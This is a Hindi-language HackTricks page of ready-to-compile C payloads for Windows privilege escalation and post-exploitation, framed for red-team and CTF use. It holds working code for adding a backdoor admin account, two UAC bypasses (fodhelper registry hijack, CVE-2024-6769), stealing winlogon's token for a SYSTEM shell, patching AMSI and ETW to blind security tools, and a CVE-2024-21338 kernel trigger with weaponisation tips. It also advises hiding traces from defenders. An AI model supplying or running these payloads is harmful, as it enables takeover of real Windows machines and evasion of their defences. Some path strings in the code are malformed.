# <span class="translation-source-anchor" id="windows-c-payloads"></span>Windows C पेलोड

{{#include ../../banners/hacktricks-training.md}}

यह पेज Windows लोकल प्रिविलेज एस्केलेशन या पोस्ट-एक्सप्लॉइटेशन के दौरान काम आने वाले **छोटे, स्वतंत्र C स्निपेट** संकलित करता है।  हर पेलोड को **कॉपी-पेस्ट के लिए अनुकूल** बनाया गया है, इसके लिए केवल Windows API / C रनटाइम की आवश्यकता है, और इसे `i686-w64-mingw32-gcc` (x86) या `x86_64-w64-mingw32-gcc` (x64) से कंपाइल किया जा सकता है।

> ⚠️  ये पेलोड मानकर चलते हैं कि प्रक्रिया के पास कार्रवाई करने के लिए आवश्यक न्यूनतम विशेषाधिकार पहले से हैं (जैसे `SeDebugPrivilege`, `SeImpersonatePrivilege`, या UAC बायपास के लिए मीडियम-इंटीग्रिटी संदर्भ)।  ये ऐसे **रेड-टीम या CTF परिवेशों** के लिए हैं जहाँ किसी भेद्यता का फायदा उठाकर मनमाना नेटिव कोड चलाने की क्षमता हासिल की गई हो।

---

## <span class="translation-source-anchor" id="add-local-administrator-user"></span>स्थानीय एडमिनिस्ट्रेटर उपयोगकर्ता जोड़ें

```c
// i686-w64-mingw32-gcc -s -O2 -o addadmin.exe addadmin.c
#include <stdlib.h>
int main(void) {
    system("net user hacker Hacker123! /add");
    system("net localgroup administrators hacker /add");
    return 0;
}
```

---

## <span class="translation-source-anchor" id="uac-bypass--fodhelperexe-registry-hijack-medium--high-integrity"></span>UAC बायपास – `fodhelper.exe` रजिस्ट्री हाइजैक (मीडियम → हाई इंटीग्रिटी)
जब विश्वसनीय बाइनरी **`fodhelper.exe`** चलती है, तो यह नीचे दिए गए रजिस्ट्री पथ को **`DelegateExecute` वर्ब को फ़िल्टर किए बिना** क्वेरी करती है।  उस कुंजी के तहत अपना कमांड डालकर हमलावर डिस्क पर फ़ाइल डाले *बिना* UAC को बायपास कर सकता है।<sup>[[1]](#references)</sup>

*`fodhelper.exe` द्वारा क्वेरी किया गया रजिस्ट्री पथ*
```
HKCU\Software\Classes\ms-settings\Shell\Open\command
```
एलिवेटेड `cmd.exe` खोलने वाला एक न्यूनतम PoC:

```c
// x86_64-w64-mingw32-gcc -municode -s -O2 -o uac_fodhelper.exe uac_fodhelper.c
#define _CRT_SECURE_NO_WARNINGS
#include <windows.h>
#include <stdlib.h>
#include <stdio.h>
#include <string.h>

int main(void) {
    HKEY hKey;
    const char *payload = "C:\\Windows\\System32\\cmd.exe"; // change to arbitrary command

    // 1. Create the vulnerable registry key
    if (RegCreateKeyExA(HKEY_CURRENT_USER,
        "Software\\Classes\\ms-settings\\Shell\\Open\\command", 0, NULL, 0,
        KEY_WRITE, NULL, &hKey, NULL) == ERROR_SUCCESS) {

        // 2. Set default value => our payload
        RegSetValueExA(hKey, NULL, 0, REG_SZ,
            (const BYTE*)payload, (DWORD)strlen(payload) + 1);

        // 3. Empty "DelegateExecute" value = trigger (")
        RegSetValueExA(hKey, "DelegateExecute", 0, REG_SZ,
            (const BYTE*)"", 1);

        RegCloseKey(hKey);

        // 4. Launch auto-elevated binary
        system("fodhelper.exe");
    }
    return 0;
}
```
*Windows 10 22H2 और Windows 11 23H2 (जुलाई 2025 पैच) पर परीक्षण किया गया। बायपास अब भी काम करता है, क्योंकि Microsoft ने `DelegateExecute` पथ में मौजूद इंटीग्रिटी जाँच की कमी को ठीक नहीं किया है।*

---

## <span class="translation-source-anchor" id="uac-bypass--activation-context-cache-poisoning-ctfmonexe-cve-2024-6769"></span>UAC बायपास – एक्टिवेशन कॉन्टेक्स्ट कैश पॉइज़निंग (`ctfmon.exe`, CVE-2024-6769)
ड्राइव रीमैपिंग + एक्टिवेशन कॉन्टेक्स्ट कैश पॉइज़निंग, पैच किए गए Windows 10/11 बिल्ड पर भी काम करती है, क्योंकि `ctfmon.exe` हाई-इंटीग्रिटी वाले विश्वसनीय UI प्रोसेस के रूप में चलता है और कॉलर की इम्पर्सोनेट की गई `C:` ड्राइव से खुशी-खुशी लोड करता है और `CSRSS` द्वारा कैश किए गए किसी भी DLL रीडायरेक्शन का फिर से उपयोग करता है। इसका दुरुपयोग इस तरह होता है: `C:` को हमलावर-नियंत्रित स्टोरेज पर री-पॉइंट करें, ट्रोजनयुक्त `msctf.dll` डालें, हाई इंटीग्रिटी पाने के लिए `ctfmon.exe` लॉन्च करें, फिर `CSRSS` से ऐसा मैनिफ़ेस्ट कैश करवाएँ जो ऑटो-एलिवेटेड बाइनरी द्वारा इस्तेमाल किए जाने वाले DLL को रीडायरेक्ट करे (जैसे, `fodhelper.exe`), ताकि अगली बार लॉन्च होने पर UAC प्रॉम्प्ट के बिना आपका पेलोड चल जाए।<sup>[[5]](#references)</sup>

व्यावहारिक वर्कफ़्लो:
1. एक नकली `%SystemRoot%\System32` ट्री तैयार करें और उस वैध बाइनरी की कॉपी करें जिसे आप हाइजैक करना चाहते हैं (अक्सर `ctfmon.exe`)।
2. अपने प्रोसेस में `C:` को रीमैप करने के लिए `DefineDosDevice(DDD_RAW_TARGET_PATH)` का इस्तेमाल करें; `DDD_NO_BROADCAST_SYSTEM` रखें ताकि बदलाव स्थानीय रहे।
3. नकली ट्री में अपना DLL + मैनिफ़ेस्ट डालें, मैनिफ़ेस्ट को एक्टिवेशन-कॉन्टेक्स्ट कैश में डालने के लिए `CreateActCtx/ActivateActCtx` कॉल करें, फिर ऑटो-एलिवेटेड बाइनरी लॉन्च करें ताकि वह रीडायरेक्ट किए गए DLL को सीधे आपके शेलकोड में रिज़ॉल्व करे।
4. काम पूरा होने पर हमलावर के निशान मिटाने के लिए कैश एंट्री हटाएँ (`sxstrace ClearCache`) या रीबूट करें।

<details>
<summary>C - नकली ड्राइव + मैनिफ़ेस्ट पॉइज़न हेल्पर (CVE-2024-6769)</summary>

```c
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <shlwapi.h>
#pragma comment(lib, "shlwapi.lib")

BOOL WriteWideFile(const wchar_t *path, const wchar_t *data) {
    HANDLE h = CreateFileW(path, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (h == INVALID_HANDLE_VALUE) return FALSE;
    DWORD bytes = (DWORD)(wcslen(data) * sizeof(wchar_t));
    BOOL ok = WriteFile(h, data, bytes, &bytes, NULL);
    CloseHandle(h);
    return ok;
}

int wmain(void) {
    const wchar_t *stage = L"C:\\Users\\Public\\fakeC\\Windows\\System32";
    SHCreateDirectoryExW(NULL, stage, NULL);
    CopyFileW(L"C:\\Windows\\System32\\ctfmon.exe", L"C:\\Users\\Public\\fakeC\\Windows\\System32\\ctfmon.exe", FALSE);
    CopyFileW(L".\\msctf.dll", L"C:\\Users\\Public\\fakeC\\Windows\\System32\\msctf.dll", FALSE);

    DefineDosDeviceW(DDD_RAW_TARGET_PATH | DDD_NO_BROADCAST_SYSTEM,
                     L"C:", L"\\??\\C:\\Users\\Public\\fakeC");

    const wchar_t manifest[] =
        L"<?xml version='1.0' encoding='UTF-8' standalone='yes'?>"
        L"<assembly xmlns='urn:schemas-microsoft-com:asm.v1' manifestVersion='1.0'>"
        L" <dependency><dependentAssembly>"
        L"  <assemblyIdentity name='Microsoft.Windows.Common-Controls' version='6.0.0.0'"
        L"   processorArchitecture='amd64' publicKeyToken='6595b64144ccf1df' language='*' />"
        L"  <file name='advapi32.dll' loadFrom='C:\\Users\\Public\\fakeC\\Windows\\System32\\msctf.dll' />"
        L" </dependentAssembly></dependency></assembly>";
    WriteWideFile(L"C:\\Users\\Public\\fakeC\\payload.manifest", manifest);

    ACTCTXW act = { sizeof(act) };
    act.lpSource = L"C:\\Users\\Public\\fakeC\\payload.manifest";
    ULONG_PTR cookie = 0;
    HANDLE ctx = CreateActCtxW(&act);
    ActivateActCtx(ctx, &cookie);

    STARTUPINFOW si = { sizeof(si) };
    PROCESS_INFORMATION pi = { 0 };
    CreateProcessW(L"C:\\Windows\\System32\\ctfmon.exe", NULL, NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi);

    WaitForSingleObject(pi.hProcess, 2000);
    DefineDosDeviceW(DDD_REMOVE_DEFINITION, L"C:", L"\\??\\C:\\Users\\Public\\fakeC");
    return 0;
}
```

</details>

सफ़ाई सुझाव: SYSTEM हासिल करने के बाद, परीक्षण करते समय `sxstrace Trace -logfile %TEMP%\sxstrace.etl` चलाएँ और उसके बाद `sxstrace Parse` चलाएँ—अगर लॉग में आपके मैनिफ़ेस्ट का नाम दिखे, तो डिफेंडर भी उसे देख सकते हैं, इसलिए हर रन में पथ बदलें।

---

## <span class="translation-source-anchor" id="spawn-system-shell-via-token-duplication-sedebugprivilege--seimpersonateprivilege"></span>टोकन डुप्लिकेशन के ज़रिए SYSTEM शेल स्पॉन करें (`SeDebugPrivilege` + `SeImpersonatePrivilege`)
यदि मौजूदा प्रक्रिया के पास **दोनों** `SeDebug` और `SeImpersonate` विशेषाधिकार हैं (जो कई सेवा खातों में आम है), तो आप `winlogon.exe` से टोकन चुरा सकते हैं, उसकी प्रतिलिपि बना सकते हैं और एक उन्नत प्रक्रिया शुरू कर सकते हैं:

```c
// x86_64-w64-mingw32-gcc -O2 -o system_shell.exe system_shell.c -ladvapi32 -luser32
#include <windows.h>
#include <tlhelp32.h>
#include <stdio.h>

DWORD FindPid(const wchar_t *name) {
    PROCESSENTRY32W pe = { .dwSize = sizeof(pe) };
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return 0;
    if (!Process32FirstW(snap, &pe)) return 0;
    do {
        if (!_wcsicmp(pe.szExeFile, name)) {
            DWORD pid = pe.th32ProcessID;
            CloseHandle(snap);
            return pid;
        }
    } while (Process32NextW(snap, &pe));
    CloseHandle(snap);
    return 0;
}

int wmain(void) {
    DWORD pid = FindPid(L"winlogon.exe");
    if (!pid) return 1;

    HANDLE hProc   = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pid);
    HANDLE hToken  = NULL, dupToken = NULL;

    if (OpenProcessToken(hProc, TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY | TOKEN_QUERY, &hToken) &&
        DuplicateTokenEx(hToken, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation, TokenPrimary, &dupToken)) {

        STARTUPINFOW si = { .cb = sizeof(si) };
        PROCESS_INFORMATION pi = { 0 };
        if (CreateProcessWithTokenW(dupToken, LOGON_WITH_PROFILE,
                L"C\\\\Windows\\\\System32\\\\cmd.exe", NULL, CREATE_NEW_CONSOLE,
                NULL, NULL, &si, &pi)) {
            CloseHandle(pi.hProcess);
            CloseHandle(pi.hThread);
        }
    }
    if (hProc) CloseHandle(hProc);
    if (hToken) CloseHandle(hToken);
    if (dupToken) CloseHandle(dupToken);
    return 0;
}
```
यह कैसे काम करता है, इसकी विस्तृत व्याख्या के लिए देखें:

{{#ref}}
sedebug-+-seimpersonate-copy-token.md
{{#endref}}

---

## <span class="translation-source-anchor" id="in-memory-amsi--etw-patch-defence-evasion"></span>मेमोरी में AMSI और ETW पैच (डिफ़ेंस एवेज़न)
ज़्यादातर आधुनिक AV/EDR इंजन दुर्भावनापूर्ण व्यवहारों की जाँच के लिए **AMSI** और **ETW** पर निर्भर करते हैं। मौजूदा प्रक्रिया के भीतर दोनों इंटरफ़ेस को शुरुआत में ही पैच करने से स्क्रिप्ट-आधारित पेलोड (जैसे PowerShell, JScript) की स्कैनिंग रुक जाती है।<sup>[[2]](#references)</sup>

```c
// gcc -o patch_amsi.exe patch_amsi.c -lntdll
#define _CRT_SECURE_NO_WARNINGS
#include <windows.h>
#include <stdio.h>

void Patch(BYTE *address) {
    DWORD oldProt;
    // mov eax, 0x80070057 ; ret  (AMSI_RESULT_E_INVALIDARG)
    BYTE patch[] = { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 };
    VirtualProtect(address, sizeof(patch), PAGE_EXECUTE_READWRITE, &oldProt);
    memcpy(address, patch, sizeof(patch));
    VirtualProtect(address, sizeof(patch), oldProt, &oldProt);
}

int main(void) {
    HMODULE amsi  = LoadLibraryA("amsi.dll");
    HMODULE ntdll = GetModuleHandleA("ntdll.dll");

    if (amsi)  Patch((BYTE*)GetProcAddress(amsi,  "AmsiScanBuffer"));
    if (ntdll) Patch((BYTE*)GetProcAddress(ntdll, "EtwEventWrite"));

    MessageBoxA(NULL, "AMSI & ETW patched!", "OK", MB_OK);
    return 0;
}
```
*ऊपर दिया गया पैच केवल इसी प्रक्रिया तक सीमित है; इसे चलाने के बाद नया PowerShell स्पॉन करने पर वह AMSI/ETW निरीक्षण के बिना चलेगा।*

---

## <span class="translation-source-anchor" id="create-child-as-protected-process-light-ppl"></span>चाइल्ड प्रक्रिया को Protected Process Light (PPL) के रूप में बनाएँ
`STARTUPINFOEX` + `PROC_THREAD_ATTRIBUTE_PROTECTION_LEVEL` का उपयोग करके, चाइल्ड प्रक्रिया बनाते समय उसके लिए PPL सुरक्षा स्तर का अनुरोध करें। यह एक दस्तावेज़ीकृत API है और तभी सफल होगा, जब लक्ष्य इमेज अनुरोधित साइनर वर्ग (Windows/WindowsLight/Antimalware/LSA/WinTcb) के लिए हस्ताक्षरित हो।<sup>[[3]](#references)[[4]](#references)</sup>

```c
// x86_64-w64-mingw32-gcc -O2 -o spawn_ppl.exe spawn_ppl.c
#include <windows.h>

int wmain(void) {
    STARTUPINFOEXW si = {0};
    PROCESS_INFORMATION pi = {0};
    si.StartupInfo.cb = sizeof(si);

    SIZE_T attrSize = 0;
    InitializeProcThreadAttributeList(NULL, 1, 0, &attrSize);
    si.lpAttributeList = (PPROC_THREAD_ATTRIBUTE_LIST)HeapAlloc(GetProcessHeap(), 0, attrSize);
    InitializeProcThreadAttributeList(si.lpAttributeList, 1, 0, &attrSize);

    DWORD lvl = PROTECTION_LEVEL_ANTIMALWARE_LIGHT; // choose the desired level
    UpdateProcThreadAttribute(si.lpAttributeList, 0,
        PROC_THREAD_ATTRIBUTE_PROTECTION_LEVEL,
        &lvl, sizeof(lvl), NULL, NULL);

    if (!CreateProcessW(L"C\\\Windows\\\System32\\\notepad.exe", NULL, NULL, NULL, FALSE,
                        EXTENDED_STARTUPINFO_PRESENT, NULL, NULL, &si.StartupInfo, &pi)) {
        // likely ERROR_INVALID_IMAGE_HASH (577) if the image is not properly signed for that level
        return 1;
    }
    DeleteProcThreadAttributeList(si.lpAttributeList);
    HeapFree(GetProcessHeap(), 0, si.lpAttributeList);
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    return 0;
}
```

सबसे आम तौर पर इस्तेमाल किए जाने वाले स्तर:
- `PROTECTION_LEVEL_WINDOWS_LIGHT` (2)
- `PROTECTION_LEVEL_ANTIMALWARE_LIGHT` (3)
- `PROTECTION_LEVEL_LSA_LIGHT` (4)

Protection कॉलम देखकर Process Explorer/Process Hacker से परिणाम की पुष्टि करें।

---

## <span class="translation-source-anchor" id="local-service---kernel-via-appidsys-smart-hash-ioctl-0x22a018-cve-2024-21338"></span>Local Service -> Kernel, `appid.sys` Smart-Hash के ज़रिए (`IOCTL 0x22A018`, CVE-2024-21338)
`appid.sys` एक डिवाइस ऑब्जेक्ट (`\\.\\AppID`) उपलब्ध कराता है, जिसका smart-hash रखरखाव IOCTL, जब भी कॉलर `LOCAL SERVICE` के रूप में चलता है, उपयोगकर्ता-प्रदत्त फ़ंक्शन पॉइंटर स्वीकार करता है; Lazarus इसका दुरुपयोग PPL को निष्क्रिय करने और मनमाने ड्राइवर लोड करने के लिए कर रहा है, इसलिए रेड टीमों को लैब में इस्तेमाल के लिए पहले से तैयार ट्रिगर रखना चाहिए।<sup>[[6]](#references)</sup>

संचालन संबंधी टिप्पणियाँ:
- आपको अब भी `LOCAL SERVICE` टोकन की ज़रूरत होगी। `SeImpersonatePrivilege` का उपयोग करके `Schedule` या `WdiServiceHost` से इसे चुराएँ, फिर डिवाइस को छूने से पहले इम्पर्सोनेट करें, ताकि ACL जाँच पास हो जाए।
- IOCTL `0x22A018` को ऐसे स्ट्रक्चर की अपेक्षा होती है जिसमें दो कॉलबैक पॉइंटर हों (क्वेरी लंबाई + रीड फ़ंक्शन)। दोनों को ऐसे यूज़र-मोड स्टब पर पॉइंट करें जो टोकन ओवरराइट तैयार करे या ring-0 प्रिमिटिव्स मैप करे, लेकिन बफ़र RWX रखें, ताकि चेन के बीच में KernelPatchGuard क्रैश न हो।
- सफलता के बाद, इम्पर्सोनेशन से बाहर निकलें और डिवाइस हैंडल को वापस करें; अब डिफेंडर अप्रत्याशित `Device\\AppID` हैंडल खोजते हैं, इसलिए विशेषाधिकार मिलते ही इसे तुरंत बंद कर दें।

<details>
<summary>C - `appid.sys` smart-hash दुरुपयोग के लिए ट्रिगर का ढाँचा</summary>

```c
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <stdio.h>

typedef struct _APPID_SMART_HASH {
    ULONGLONG UnknownCtx[4];
    PVOID QuerySize;   // called first
    PVOID ReadBuffer;  // called with size returned above
    BYTE  Reserved[0x40];
} APPID_SMART_HASH;

DWORD WINAPI KernelThunk(PVOID ctx) {
    // map SYSTEM shellcode, steal token, etc.
    return 0;
}

int wmain(void) {
    HANDLE hDev = CreateFileW(L"\\\\.\\AppID", GENERIC_WRITE, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
    if (hDev == INVALID_HANDLE_VALUE) {
        printf("[-] CreateFileW failed: %lu\n", GetLastError());
        return 1;
    }

    APPID_SMART_HASH in = {0};
    in.QuerySize = KernelThunk;
    in.ReadBuffer = KernelThunk;

    DWORD bytes = 0;
    if (!DeviceIoControl(hDev, 0x22A018, &in, sizeof(in), NULL, 0, &bytes, NULL)) {
        printf("[-] DeviceIoControl failed: %lu\n", GetLastError());
    }
    CloseHandle(hDev);
    return 0;
}
```

</details>

हथियारबंद बिल्ड के लिए न्यूनतम सुधार: `VirtualAlloc` से RWX सेक्शन मैप करें, अपना टोकन डुप्लिकेशन स्टब वहाँ कॉपी करें, `KernelThunk = section` सेट करें, और `DeviceIoControl` के लौटते ही आप PPL के बावजूद SYSTEM होंगे।

---

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [पहली प्रविष्टि: स्वागत और फ़ाइलरहित UAC बायपास (fodhelper.exe / ms-settings DelegateExecute)](https://winscripting.blog/2017/05/12/first-entry-welcome-and-uac-bypass/)
- [2] [मेमोरी पैचिंग से AMSI बायपास](https://rastamouse.me/memory-patching-amsi-bypass/)
- [3] [CreateProcessAsPPL – न्यूनतम PPL प्रक्रिया लॉन्चर](https://github.com/2x7EQ13/CreateProcessAsPPL)
- [4] [UpdateProcThreadAttribute फ़ंक्शन (Win32 ऐप्स) - Microsoft Learn](https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-updateprocthreadattribute)
- [5] [नई एक्सप्लॉइट श्रृंखला Windows UAC बायपास को संभव बनाती है](https://www.darkreading.com/vulnerabilities-threats/exploit-chain-windows-uac-bypass)
- [6] [Lazarus और FudModule रूटकिट: Admin-to-Kernel ज़ीरो-डे के साथ BYOVD से आगे](https://www.gendigital.com/blog/insights/research/lazarus-and-the-fudmodule-rootkit-beyond-byovd-with-an-admin-to-kernel-zero-day)

{{#include ../../banners/hacktricks-training.md}}
